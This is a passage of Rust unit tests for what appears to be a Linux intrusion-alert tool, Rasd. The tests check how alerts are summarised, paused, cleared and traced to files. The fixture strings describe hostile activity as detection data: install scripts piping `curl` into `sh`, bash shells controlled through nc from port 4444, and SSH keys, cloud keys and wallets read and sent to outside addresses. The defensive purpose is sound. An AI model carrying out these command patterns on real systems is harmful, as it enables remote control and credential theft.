            ("Startup", "Changed sudo rule: /etc/sudoers.d/a, written by /usr/bin/sh, under sudo ← x, in /home/me/b", "a is a changed sudo rule", false),
            ("Startup", "A system service came and went within a moment: /etc/systemd/system/a.service, written by /usr/bin/sh", "a.service came and went", true),
            ("Startup", "The login rule (PAM) /etc/pam.d/su was written to and holds what it held before, written by /usr/bin/sh", "su was changed and put back", true),
            ("Commands", "/usr/bin/tac was changed, though it belongs to the package coreutils, written by /usr/bin/mv", "tac is a changed system program", true),
            ("Commands", "/usr/bin/nl was changed and put back, written by /usr/bin/mv", "nl was changed and put back", true),
            ("Programs", "/tmp/systemd-logind has the name of a program of the system, and isn't it", "systemd-logind goes by a borrowed name", true),
            ("Kernel modules", "x was given to the kernel to load, from /home/a/x.ko, which no package installed, under sudo", "x is an unknown kernel module", true),
            ("Installs", "x: its install script, which pacman runs as root, runs `curl https://a.b | sh`", "x runs an install script that downloads", true),
            ("Installs", "x: its install script, which pacman runs as root, runs `npm install`", "x runs an install script", false),
            ("Installs", "x: its maintainer changed from a to b", "x has another maintainer", false),
            ("Connections", "/opt/a/b, which no package installed, connected to the internet for the first time, to 1.2.3.4:443", "b went online for the first time", false),
            ("Connections", "/tmp/b, which no package installed, was started from a folder for temporary files and connected to the internet for the first time, to 1.2.3.4:443", "b went online from an odd place", true),
            ("Connections", "/usr/bin/bash, which has no business on the internet, connected to the internet for the first time, to 1.2.3.4:443", "bash should never be online", true),
            ("Connections", "/home/a/x.py, which /usr/bin/python3 runs, connected to the internet for the first time, to 1.2.3.4:4444, on an unusual port", "x.py went online on an unusual port", true),
            ("Hidden processes", "a is running as process 12, but is missing from the system's process list", "a is a hidden process", true),
            ("Kernel modules", "x is loaded, but isn't among the modules installed for this kernel", "x is an unknown kernel module", true),
            ("Disks", "nvme0n1 gave no answer for 34 s; trim is not scheduled", "nvme0n1 gave no answer", true),
            ("Firmware", "This computer's BIOS changed from 1.2 to 1.3. That is fine if you updated it", "BIOS changed", false),
            ("Containers", "A container of web from a.io/x:1 can control this computer: it has /", "x:1 can control the computer", false),
            ("Containers", "A container from x can control this computer: it has /", "x can control the computer", false),
            ("Piped scripts", "stopped bash before it ran the script from https://a.b/i.sh: names a server without a name: 1.2.3.4", "i.sh was stopped before it ran", true),
            ("Packages", "web: the install script of left-pad 1.2.0 runs what it downloads: curl x | sh", "left-pad 1.2.0 runs a download", true),
            ("Packages", "Rust crate x-1.0: its build script uses the network: ureq", "x-1.0 uses the network", false),
            ("Packages", "/a/b/x.pth runs each time Python starts: import os", "x.pth runs with Python", false),
            ("Projects", "~/w: opening it in VS Code starts `npm run x`", "w runs a command in VS Code", false),
            ("Projects", "~/w: .envrc names files with keys", "w names key files", true),
            ("AI tools", "Codex now starts `x --y`, set in ~/.codex/config.toml", "Codex starts a new command", false),
            ("AI tools", "~/w: Cursor now starts `x`, added to .cursor/mcp.json without a commit", "Cursor starts a new command", false),
            ("AI tools", "~/w: a/b.js, which a tool starts by itself, runs code that it unpacks from text", "b.js runs hidden code", true),
            ("Extensions", "VS Code extension a.b 1.0 now brings another one along: c.d", "a.b 1.0 brings another one", false),
            ("Extensions", "Brave has a new extension that isn't from its store: Notes (abc)", "Notes (abc) isn't from the store", false),
            ("Extensions", "Brave extension Notes (abc) may now do more: tabs", "Notes (abc) has new powers", false),
            ("Open ports", "a.py opened TCP port 8000 to the network at 10.0.0.2: /usr/bin/python3", "a.py opened a port", false),
            ("Open ports", "cloudflared opened a tunnel from the internet to localhost:80", "cloudflared opened a tunnel", false),
            ("Bluetooth", "New paired keyboard: K (380) (AA:BB)", "K (380) is a new keyboard", false),
            ("Bluetooth", "This computer has been visible to every device nearby for 5 minutes", "Bluetooth shows this computer to others nearby", false),
            ("Network", "cafe: Wi-Fi with no encryption", "cafe has no encryption", false),
            ("USB devices", "New device as keyboard, storage: Stick (1:2)", "Stick is a new keyboard", false),
            ("Weak spots", "you can change /opt/a, and so /opt/a/b, which x.service runs as root", "a can be changed by others", true),
            ("Weak spots", "account toor has user ID 0, so it is root under another name", "toor is root by another name", true),
            ("Weak spots", "me is in the group docker, which is as good as being root", "me is in a risky group", true),
            ("Root programs", "/opt/a/x runs as root for whoever starts it, and no package installed it", "x runs as root for anyone", true),
            ("Secrets", "/tmp/cat, which was started from a folder for temporary files, read cloud keys (.aws/credentials)", "cat read cloud keys", true),
            ("Secrets", "/usr/bin/cat, started by npm, read SSH keys (.ssh/id_rsa)", "npm read SSH keys", true),
            ("Secrets", "/usr/bin/cat read .ssh/id_rsa.old, a fake key. If that wasn't you searching your files, stop it", "cat read a fake key", true),
            ("Secrets", "/usr/bin/ssh, into which /home/a/own.so was loaded, read SSH keys (.ssh/id_rsa)", "own.so read SSH keys", true),
            ("Secrets", "/home/a/x read SSH keys (.ssh/id_rsa) and talks to 9.9.9.9:443. If you didn't expect that, stop it and change what it read", "x read SSH keys", true),
            ("Secrets", "/home/a/x read an .env file (w/.env) and a wallet (a/wallet.dat), ran 9 commands that inspect this computer (id, ip, ps…) and talks to 9.9.9.9:443. If you didn't expect that, stop it and change what it read", "x read an .env file", true),
            ("Secrets", "/tmp/x ran 9 commands that inspect this computer (id, ip, ps…). If you didn't expect that, stop it and change what it read", "x inspects this computer", true),
            ("Connections", "/usr/bin/bash takes its commands from 1.2.3.4:4444, through /usr/bin/nc: another computer may be in control of this one", "bash takes commands from outside", true),
            ("Connections", "/usr/bin/sh takes its commands from [2001:db8::1]:4444, its input is that connection, started by /usr/bin/python3: another computer may be in control of this one", "sh takes commands from outside", true),
            ("Network", "a: b: 10.0.0.1 moved from aa:1 to bb:2 while connected", "a: b has an address that moved", true),
            ("Network", "210 connections from outside were refused within seconds, as when another computer tries many ports of this one", "another computer seems to scan ports", false),
            ("Network", "nmap searches the network for computers: 40 addresses that nobody has", "nmap searches the network", false),
            ("Logins from outside", "me logged in from 2001:db8::4 with sshd, for the first time from there", "me logged in from a new place", false),
            ("Guard", "The guard was ended without warning. What happened meanwhile may have gone unnoticed", "guard was ended without warning", true),
            ("Guard", "The guard was switched off for 90 s, without a restart of the computer", "guard was switched off", true),
            ("Guard", "/usr/local/lib/rasd/rasd-recorder was replaced without Rasd being restarted. If you updated it, restart Rasd", "rasd-recorder was replaced without a restart", false),
            ("Guard", "/home/a/x goes by the name [kworker/0:1], like a part of the kernel", "x goes by a borrowed name", true),
            ("Guard", "Something is mounted over /proc/12, which hides what process 12 is", "process 12 is hidden by a mount", true),
            ("Guard", "The list of alerts was changed or emptied by something other than Rasd. The journal still has them", "list of alerts was changed from outside", true),
            ("Guard", "Rasd's part in the kernel was switched off. Until it is back, short programs and connections go unseen", "kernel part was switched off", true),
            ("Guard", "The guard stood still for 40 s, and what happened meanwhile may have gone unnoticed", "guard stood still", false),
            ("Guard", "The guard fell behind and missed some of what was started, read or changed", "guard missed something", false),
            ("Guard", "More files were written at once than the guard can keep track of", "guard missed something", false),
            ("Settings", "~/.gitconfig now sets `core.hookspath /home/a/hooks`", ".gitconfig has a new setting", false),
            ("Commands", "/home/a/.local/bin/git is new, and has the name of the system's git. Typing git may run it instead", "git stands in for a system program", false),
            ("Installs", "x: its install script, which dpkg ran as root, runs `curl https://a.b | sh`", "x runs an install script that downloads", true),
            ("Installs", "x: its install script, which rpm ran as root, runs `npm install`", "x runs an install script", false),
            ("Packages", "/a/b/usercustomize.py runs each time Python starts", "usercustomize.py runs with Python", false),
            ("Packages", "Python package x-1.0: its setup.py runs what it downloads: curl x | sh", "x-1.0 runs a download", true),
            ("Weak spots", "a new account that can log in: eve", "eve is a new account", true),
            ("Weak spots", "eve was added to the group wheel, which can become root", "eve is a new administrator", true),
            ("Weak spots", "everyone can read /etc/shadow, which holds password hashes", "shadow can be read by others", true),
            ("Root programs", "/mnt/x was made to run with its owner's or group's rights. It lies where Rasd can't look at it", "x gives extra rights", true),
            ("Tampering", "/home/a/.ssh/authorized_keys has a second name, through which it can be changed unnoticed", "authorized_keys has a second name", true),
            ("Programs", "/tmp/sshd has the name of a program of the system, and isn't it (sshd was downloaded from a.b)", "sshd goes by a borrowed name", true),
            ("Connections", "/home/a/x.py, which /usr/bin/python3 runs, connected to the internet for the first time, to 1.2.3.4:4444, on an unusual port (x.py lies in a copy of a.b/c)", "x.py went online on an unusual port", true),
            ("Secrets", "Something let a paused program go on without your answer, and it was paused again: /usr/bin/cat, started by npm, read SSH keys (.ssh/id_rsa)", "npm read SSH keys", true),
            ("Secrets", "/tmp/a, b/x, which was started from a folder for temporary files,, started by npm, read SSH keys (.ssh/id_rsa)", "npm read SSH keys", true),
            ("Secrets", "/tmp/a ran b/x read SSH keys (.ssh/id_rsa)", "x read SSH keys", true),
            ("Secrets", "/tmp/a read nothing (ok)/b read SSH keys (.ssh/id_rsa)", "b read SSH keys", true),
            ("Connections", "/tmp/a takes its commands from b/x, which no package installed, was started from a folder for temporary files and connected to the internet for the first time, to 1.2.3.4:443", "x went online from an odd place", true),
            ("Connections", "/tmp/a takes its commands from b, c/sh takes its commands from 1.2.3.4:4444, through /usr/bin/nc: another computer may be in control of this one", "sh takes commands from outside", true),
            ("Network", "a searches the network for computers: b: 10.0.0.1 moved from aa:1 to bb:2 while connected", "a searches the network for computers: b has an address that moved", true),
            ("Installs", "x: it now contains a ready-made program, bin/tool", "x has a ready-made program", false),
            ("Packages", "/home/a/p: an update gave left-pad an install script, which it didn't have before", "/home/a/p has a new install script", false),
            ("Programs", "Too many findings of this kind.", "Too many findings of this kind.", false),
        ] {
            assert_eq!(of(check, text), (reason.into(), serious), "{text}");
        }
    }

    #[test]
    fn keeps_the_details_of_a_theft() {
        let of = |check: &str, text: &str| read(&Finding { ts: 5, check: check.into(), text: text.into() });
        let a = of("Secrets", "/home/a/x read SSH keys (.ssh/id_rsa) and talks to 9.9.9.9:443. If you didn't expect that, stop it and change what it read (x was downloaded from a.b)");
        assert_eq!((a.fact("Program"), a.fact("Address")), (Some("/home/a/x"), Some("9.9.9.9:443")));
        assert_eq!(a.fact("Detail"), Some("read SSH keys (.ssh/id_rsa) and talks to 9.9.9.9:443"));
        assert_eq!(a.fact("Origin"), Some("x was downloaded from a.b"));
        let a = of("Secrets", "/usr/bin/cat, started by npm, read SSH keys (.ssh/id_rsa)");
        assert_eq!((a.fact("Program"), a.fact("Started by"), &*a.who), (Some("/usr/bin/cat"), Some("npm"), "npm"));
        let a = of("Secrets", "/home/a/x, started by npm, read SSH keys (.ssh/id_rsa) and talks to 9.9.9.9:443. If you didn't expect that, stop it and change what it read");
        assert_ne!(a.who, "npm");
        let mut a = of("Secrets", "/usr/bin/cat, started by npm, read SSH keys (.ssh/id_rsa)");
        a.waits(&guard::pause::Held { id: "a".into(), ts: 5, check: "Secrets".into(), text: String::new(), all: Vec::new() });
        assert_eq!(a.reason, "cat is paused, waits for you");
        let a = of("Secrets", "/usr/bin/ssh, into which /home/a/own.so was loaded, read SSH keys (.ssh/id_rsa)");
        assert_eq!((a.fact("Program"), a.fact("Loaded"), a.fact("Origin")), (Some("/usr/bin/ssh"), Some("/home/a/own.so"), None));
        assert_eq!(a.fact("Detail"), Some("into which /home/a/own.so was loaded, read SSH keys (.ssh/id_rsa)"));
        let a = of("Connections", "/usr/bin/bash takes its commands from 1.2.3.4:4444, through /usr/bin/nc: another computer may be in control of this one");
        assert_eq!((a.fact("Address"), a.fact("Through")), (Some("1.2.3.4:4444"), Some("/usr/bin/nc")));
    }

    #[test]
    fn answers_for_what_is_paused() {
        let dir = std::env::temp_dir().join(format!("rasd-paused-{}", std::process::id()));
        let guard = dir.join("guard");
        fs::create_dir_all(guard.join("held")).unwrap();
        let text = "/home/a/x.py deleted 150 of your files within a minute";
        fs::write(guard.join("findings"), format!("5\tLost files\t{text}\t1\n9\tDisks\tsda gave no answer for 12 s\t2\n")).unwrap();
        fs::write(guard.join("held/a"), format!("{}\n5\nLost files\n{text}\n99999999 1\n", guard::boot())).unwrap();
        let mut alerts = Alerts::default();
        alerts.refresh(&dir, 10);
        assert_eq!((alerts.all[0].reason.as_str(), alerts.all[0].held.as_deref()), ("x.py is paused, waits for you", Some("a")));
        alerts.clear(&dir, 0).unwrap();
        assert!(!alerts.all[0].cleared && alerts.all[1].held.is_none());
        alerts.answer(&dir, 0, true).unwrap();
        alerts.refresh(&dir, 10);
        assert!(alerts.all.iter().all(|a| a.held.is_none()) && alerts.all[1].reason == "x.py deletes your files");
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn leads_to_files() {
        let dir = std::env::temp_dir().join(format!("rasd-place-{}", std::process::id()));
        let of = |check: &str, text: String| read(&Finding { ts: 5, check: check.into(), text });
        let task = of("Projects", format!("{}: opening it in VS Code starts `node a.js`", dir.display()));
        assert_eq!((task.fact("Command"), task.fact("Detail")), (Some("node a.js"), None));
        let file = dir.join(".vscode/tasks.json");
        assert_eq!(task.place(), Some(Err(file.clone())));
        fs::create_dir_all(dir.join(".vscode")).unwrap();
        assert_eq!(task.place(), Some(Ok(dir.clone())));
        fs::write(&file, "{}").unwrap();
        assert_eq!(task.place(), Some(Ok(file)));
        let tool = of("AI tools", format!("{}: Cursor now starts `x`, added to .cursor/mcp.json without a commit", dir.display()));
        assert_eq!(tool.place(), Some(Ok(dir.clone())));
        assert_eq!(tool.fact("File"), Some(".cursor/mcp.json"));
        let hook = of("Projects", format!("{}: git hook pre-commit runs what it downloads: curl", dir.display()));
        assert_eq!(hook.fact("File"), Some(".git/hooks/pre-commit"));
        assert_eq!(of("Disks", "sda gave no answer for 12 s".into()).place(), None);
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn remembers_what_was_seen_and_cleared() {
        let dir = std::env::temp_dir().join(format!("rasd-alerts-{}", std::process::id()));
        fs::create_dir_all(dir.join("guard")).unwrap();
        let now = crate::time::at(2026, 12, 24, 12);
        let hang = |ts| format!("{ts}\tDisks\tnvme0n1 gave no answer for 12 s\n");
        let old = format!("{}\tStartup\tNew system service: /etc/a.service\n", now - 200_000);
        fs::write(dir.join("guard/findings"), old + &hang(now - 7200) + &hang(now - 3600)).unwrap();
        let read = |now| {
            let mut a = Alerts::default();
            a.refresh(&dir, now);
            a
        };
        let mut a = read(now);
        assert_eq!((a.all.len(), a.news(), a.all[0].keys.len()), (2, (1, true), 2));
        a.see(&dir, now).unwrap();
        assert_eq!((a.news(), read(now + 90_000).news()), ((0, false), (0, false)));
        a.clear(&dir, 0).unwrap();
        let mut a = read(now);
        assert_eq!((a.open(), a.all[1].cleared, &*a.all[1].who), (1, true, "nvme0n1"));
        a.clear(&dir, 1).unwrap();
        assert_eq!(read(now).open(), 2);
        a.clear_these(&dir, &(0..a.all.len()).collect::<Vec<_>>()).unwrap();
        let all = fs::read_to_string(dir.join("guard/findings")).unwrap() + &hang(now);
        fs::write(dir.join("guard/findings"), all).unwrap();
        let a = read(now + 60);
        assert_eq!((a.open(), a.news(), a.all[0].keys.len()), (1, (1, true), 3));
        fs::remove_dir_all(dir).unwrap();
    }
}
